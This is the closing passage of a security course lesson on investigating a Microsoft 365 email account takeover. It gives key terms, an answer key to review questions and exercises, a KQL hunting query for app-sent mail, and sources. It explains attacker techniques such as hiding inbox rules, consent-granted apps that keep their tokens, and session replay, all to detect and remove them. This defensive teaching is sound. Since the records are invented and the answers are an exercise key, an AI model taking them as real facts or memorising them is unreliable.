- The unified audit log can hold part of what an app did: `Send` and `MailItemsAccessed`. The Microsoft Graph activity logs showed all of it here. Its last access token kept working until 08:59, an hour after it was issued, though the grant was gone at 08:34.

### Key terms

- **Unified audit log:** The Microsoft 365 services' audit records, searched in Microsoft Purview or read through the Office 365 Management Activity API, with a common schema (`CreationTime`, `RecordType`, `Operation`, `UserId`, `ClientIP`).
- **Email hiding rule:** An inbox rule an attacker makes to keep the user from seeing certain mail, by moving it to a folder nobody opens, marking it read or deleting it (ATT&CK T1564.008).
- **Verified publisher:** An app publisher whose organization Microsoft has verified as authentic, shown by a blue badge on the consent prompt; Microsoft recommends allowing user consent only for apps from one.
- **Microsoft Graph activity logs:** An audit trail of every HTTP request Microsoft Graph receives for a tenant (method, URI, status, app, user, address, token), turned on with a diagnostic setting and needing Entra ID P1 or P2.

## Check your answers

1. **The 10:41:07 and 10:44:52 sign-ins, and their `SessionId`.** Both carry session `6f1c2d8e`, the first interactive from the proxy's address, the second non-interactive from `198.51.100.23`.
2. **So that no later rule acts on the message.** `New-InboxRule`'s documentation says `-StopProcessingRules $true` stops processing more rules, so a rule further down, such as one that forwards a copy to the finance team, never sees the hidden mail.
3. **Because the app has its own tokens.** The consent gave it `Mail.Read`, `Mail.Send` and `offline_access`, so it can get refresh tokens and keep reading and sending mail as `jlee` without their password or their session. A password reset doesn't touch those tokens. Revoking their sessions invalidates them, but the grant stays, so the app is one sign-in away from new ones; removing the grant closes that. The third section shows the app's last access token working for the rest of its hour either way.
4. **Turning off external forwarding and limiting consent stopped neither the hiding rule nor the reading; the passkey stopped the next attack at step 1.** The two settings took away the forward and the consent. A passkey with no relayable fallback meant the proxy couldn't complete MFA, so there was no session to replay.
5. **Because you can't count on a reset to end every session that already exists.** Microsoft's table shows that it ends some kinds and leaves others. `Revoke-MgUserSignInSession` ends the sessions and invalidates the refresh tokens, and the replay on December 9 was refused because of it.
6. **Because the consent was refused, so no "Consent to application" record was written.** In a real tenant that only changed the setting, the first grant would still be there: Microsoft says consent settings affect only future consent, and existing grants remain until someone removes them. There would be no new alert, but the app would still be reading mail.

7. **The access token it already held.** `tok022` was issued at 07:59, before anything was revoked, and an access token lasts an hour by default. Revoking the sessions at 08:30 stopped the app getting a new one, and removing the grant at 08:34 stopped any future one, but neither recalls a token already issued to an app that isn't CAE capable. At 08:59 the token expired, Graph answered 401, and the refresh failed with 50173.
8. **That the app asked Graph to send mail as `jlee`, and Graph accepted it.** `202 Accepted`, from `203.0.113.145`, on a token with `Mail.Send`. The table has no request body, so recipients, subject and text are missing. Look for a `Send` record of that minute in the unified audit log. The sent message should be in Jordan's Sent Items unless the app asked otherwise; a content search of their mailbox, and the copy finance received, give the rest. Look at once: if it holds bank details, finance has to call the bank.

**Try it answers.**

1. Part 1: 0 alerts on the ordinary week; after the variant, the `Set-InboxRule` hiding alert on `Newsletters` and the forwarding alert. `remove-rules` keeps `Newsletters` because the model only removes rules Jordan didn't make. A real response has to read every rule's actions, and restore or remove any rule the attacker changed, even one the user made.
2. Part 2: 2 alerts before the change (the hiding rule and the forward), 3 after. A keyword condition catches rules in any folder. Keep it quiet for the newsletters rule by requiring a move, delete or mark-read action together with one of the listed keywords.
3. Part 3: money first. Search for payments and for messages about bank details sent from or to `aokafor`'s mailbox since the first bad sign-in (mail flow and a content search show them), ask finance by phone to hold open payments, and have every supplier whose details changed called on a number already on file. If a payment went out, finance calls the bank at once for a recall. MAIL READ shows that the attacker read the mail and FORWARD OUT that copies left, so ask even though nobody reported a loss. Then save the evidence (the logs, the list of rules with their actions, any consent grant). Then the account: disable it, or reset the password if that can't be done (confirm with an Entra audit "Disable account" or "Reset password" record), revoke sessions (a replay of the old session fails, a 50074 or nothing after it), review MFA methods (Entra audit records for methods added), look for consent grants anyway ("Consent to application" in the Entra audit log), remove the rules and mailbox forwarding (`Remove-InboxRule` and `Set-InboxRule` records in the unified audit log, and no more forwarded messages in mail flow). Then look past `aokafor`: the same addresses in everyone's sign-ins, the same outside mailbox in everyone's rules and in mail flow, the same message in every mailbox. Every hit gets the same steps. Last, a new password (an Entra audit "Reset password" record), then enable the account, and watch `MailItemsAccessed` for it from any address it didn't sign in from.
4. Part 4: for example `MicrosoftGraphActivityLogs | where TimeGenerated > ago(7d) | where RequestMethod == "POST" and RequestUri endswith "/sendMail" | join kind=leftouter (AADNonInteractiveUserSignInLogs | project UniqueTokenIdentifier, AppDisplayName) on $left.SignInActivityId == $right.UniqueTokenIdentifier | summarize Users = dcount(UserId), Requests = count() by AppId, AppDisplayName`. Read first an app that sends as many users, or one with no name: an empty `AppDisplayName` means no sign-in record joined, which is itself worth asking about.

## Sources and further reading

Sources and facts checked as of December 12, 2026, read in a browser on the course's test PC; the sources for the Graph activity log section were read on December 19, 2026. Every block above ran in WSL2 Ubuntu 24.04 as an ordinary user, in a fresh home folder, and every output is copied from that run. The records are made up; their field names and values come from the pages below.

- Microsoft Learn, [SigninLogs table reference](https://learn.microsoft.com/en-us/azure/azure-monitor/reference/tables/signinlogs): `ResultType`, `IsInteractive` and what interactive and non-interactive mean, `ConditionalAccessStatus`, `AuthenticationRequirement` and `SessionId`.
- Microsoft Learn, [Microsoft Entra audit log activity reference](https://learn.microsoft.com/en-us/entra/identity/monitoring-health/reference-audit-activities): "Consent to application", "Add delegated permission grant", "Disable account", "Reset password" and the Conditional Access policy activities.
- Microsoft Learn, [Office 365 Management Activity API schema](https://learn.microsoft.com/en-us/office/office-365-management-api/office-365-management-activity-api-schema): the common schema, record types 1 and 50, `Operation` as the cmdlet name, `Parameters`, and the mailbox `SessionId`.
- Microsoft Learn, [Use MailItemsAccessed to investigate compromised accounts](https://learn.microsoft.com/en-us/purview/audit-log-investigate-accounts): on by default with E3 and E5, sync and bind, two-minute aggregation and `OperationCount`; all mail protocols, REST included (read again January 1, 2027).
- Microsoft Learn, [Audit log activities](https://learn.microsoft.com/en-us/purview/audit-log-activities): `New-InboxRule`, `Set-InboxRule`, `UpdateInboxRules`, 180-day mailbox audit retention, and Exchange admin logging leaving out `Get-` and `Search-` cmdlets.
- Microsoft Learn, [New-InboxRule](https://learn.microsoft.com/en-us/powershell/module/exchangepowershell/new-inboxrule): `-SubjectOrBodyContainsWords`, `-MoveToFolder`, `-MarkAsRead`, `-DeleteMessage`, `-StopProcessingRules` and `-ForwardTo`.
- Microsoft Learn, [Responding to a compromised email account](https://learn.microsoft.com/en-us/defender-office-365/responding-to-a-compromised-email-account): the symptoms (forwarding to unknown addresses, rules moving mail to Notes, Junk Email or RSS Subscriptions) and the response steps, `Revoke-MgUserSignInSession` and `Get-InboxRule -IncludeHidden`.
- The same page, read again January 1, 2027 (last updated July 17, 2026): disabling the account "is preferred and highly recommended until you complete the investigation", the reset as "the next best step", and a new password before the account is enabled again.
- Microsoft Learn, [Manage mailbox auditing](https://learn.microsoft.com/en-us/purview/audit-mailboxes) (read January 1, 2027): `Send` and `MailItemsAccessed` among the actions logged by default, and how to check the settings.
- Microsoft Learn, [Disable user sign-in for an application](https://learn.microsoft.com/en-us/entra/identity/enterprise-apps/disable-user-sign-in-portal) (read January 1, 2027): blocks token issuance for one app in the tenant.
- FBI Internet Crime Complaint Center, [Business Email Compromise](https://www.ic3.gov/CrimeInfo/BEC) (read January 1, 2027): contact the originating bank as soon as fraud is recognized and ask for a recall or reversal, then file a complaint.
- Microsoft Learn, [Control automatic external email forwarding](https://learn.microsoft.com/en-us/defender-office-365/outbound-spam-policies-external-email-forwarding): Automatic, On and Off, and the 5.7.520 bounce.
- Microsoft Learn, [Configure how users consent to applications](https://learn.microsoft.com/en-us/entra/identity/enterprise-apps/configure-user-consent): the default user consent, the verified publisher recommendation, and existing grants remaining.
- Microsoft Learn, [Publisher verification](https://learn.microsoft.com/en-us/entra/identity-platform/publisher-verification-overview): a verified publisher's organization has been verified as authentic by Microsoft, and the blue badge on the consent prompt.
- Microsoft Learn, [App consent grant investigation](https://learn.microsoft.com/en-us/security/zero-trust/security-operations-playbook-app-consent): Principal and AllPrincipals consent, and the root delegated permissions misused in consent phishing.
- MITRE ATT&CK, [T1564.008 Email Hiding Rules](https://attack.mitre.org/techniques/T1564/008/), [T1114.003 Email Forwarding Rule](https://attack.mitre.org/techniques/T1114/003/) and [T1528 Steal Application Access Token](https://attack.mitre.org/techniques/T1528/).
- IETF, [RFC 5737: IPv4 Address Blocks Reserved for Documentation](https://www.rfc-editor.org/rfc/rfc5737): the three address ranges the records use.
- Microsoft Learn, [Microsoft Graph activity logs](https://learn.microsoft.com/en-us/graph/microsoft-graph-activity-logs-overview): what is logged, the P1 or P2 license, Security Administrator, the three destinations, the `MicrosoftGraphActivityLogs` columns, the 30-minute and 2-hour delivery times, the size estimate, no filtering in diagnostic settings, and the join on `SignInActivityId`.
- Microsoft Learn, [Revoke user access in Microsoft Entra ID](https://learn.microsoft.com/en-us/entra/identity/users/users-revoke-access) (read again January 2, 2027): for a synchronized account, disable it in on-premises AD and reset the password twice; disable the user's registered devices; access tokens last 1 hour by default, access ends when the access token expires, and continuous access evaluation for CAE-capable apps.
- Microsoft Learn, [user: revokeSignInSessions](https://learn.microsoft.com/en-us/graph/api/user-revokesigninsessions): invalidates all the refresh tokens issued to applications for a user, after a possible delay of a few minutes.
- Microsoft Learn, [Refresh tokens in the Microsoft identity platform](https://learn.microsoft.com/en-us/entra/identity-platform/refresh-tokens): the revocation table, including a confidential client's token surviving an admin password reset in the Entra admin center.
- Microsoft Learn, [Microsoft Entra authentication and authorization error codes](https://learn.microsoft.com/en-us/entra/identity-platform/reference-error-codes): AADSTS50173.
- Microsoft Learn, [user: sendMail](https://learn.microsoft.com/en-us/graph/api/user-sendmail): `202 Accepted`, `saveToSentItems` defaulting to true, and `Mail.Send`.

---

Previous: [DSRM and LSA packages on a domain controller](C-16_dsrm-and-lsa-packages-on-a-domain-controller.md) (Lesson C.16)

[Elective C overview](00_Module_overview.md)

Next: [Mission C](99_Mission.md)
